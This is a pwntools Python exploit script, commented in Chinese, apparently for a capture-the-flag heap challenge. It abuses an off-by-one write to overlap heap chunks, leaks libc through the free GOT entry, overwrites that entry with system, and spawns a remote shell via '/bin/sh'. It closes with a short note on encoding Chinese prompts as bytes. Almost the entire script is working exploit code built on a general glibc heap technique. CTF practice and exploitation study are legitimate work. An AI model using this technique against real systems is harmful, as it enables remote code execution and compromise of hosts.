from pwn import *

# 适用：菜单堆题，add 分配 struct(0x10) + content(size)；edit 存在 read(content, size+1)
# 思路：off-by-one 改下一个 chunk 的 size -> free 造跨块 -> 重新 malloc 出结构体/内容重叠 -> 改 GOT
context(arch='amd64', os='linux', log_level='info')

HOST = 'HOST'
PORT = 9999
FREE_OFF = 0x844f0        # libc 里 free 的偏移（按题目 libc 改）
SYSTEM_OFF = 0x45390      # libc 里 system 的偏移

elf = ELF('./chal')
p = remote(HOST, PORT)


def add(size, data):
    p.sendlineafter(b'Your choice :', b'1')
    p.sendlineafter(b'Size of Heap :', str(size).encode())
    p.sendafter(b'Content of heap:', data)
    p.recvuntil(b'SuccessFul')


def edit(idx, data):
    p.sendlineafter(b'Your choice :', b'2')
    p.sendlineafter(b'Index :', str(idx).encode())
    p.sendafter(b'Content of heap : ', data)
    p.recvuntil(b'Done !')


def show(idx):
    p.sendlineafter(b'Your choice :', b'3')
    p.sendlineafter(b'Index :', str(idx).encode())
    p.recvuntil(b'Content : ')
    return u64(p.recv(6).ljust(8, b'\x00'))


def delete(idx):
    p.sendlineafter(b'Your choice :', b'4')
    p.sendlineafter(b'Index :', str(idx).encode())
    p.recvuntil(b'Done !')


# ① 两块相邻：0x18 让 usable 正好 0x18，edit +1 才越界
add(0x18, b'A' * 0x18)
add(0x10, b'B' * 0x10)

# ② 越界 1 字节：下一个结构体 chunk 的 size 0x21 -> 0x41（0x40 | PREV_INUSE）
edit(0, b'A' * 0x18 + p8(0x41))

# ③ free 后两个 bin 内存重叠
delete(1)

# ④ 重新 malloc：struct 拿 D、content 拿 C；偏移见 wp 的表
add(0x30, b'A' * 0x18 + p64(0x21) + p64(7) + p64(elf.got['free']))

# ⑤ 任意读
free_leak = show(1)
libc_base = free_leak - FREE_OFF
assert libc_base & 0xfff == 0, 'libc 版本不对'
print('[free] %#x  [base] %#x' % (free_leak, libc_base))

# ⑥ 任意写 + 触发
edit(1, p64(libc_base + SYSTEM_OFF))
add(0x10, b'/bin/sh\x00')
delete(2)

p.interactive()

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
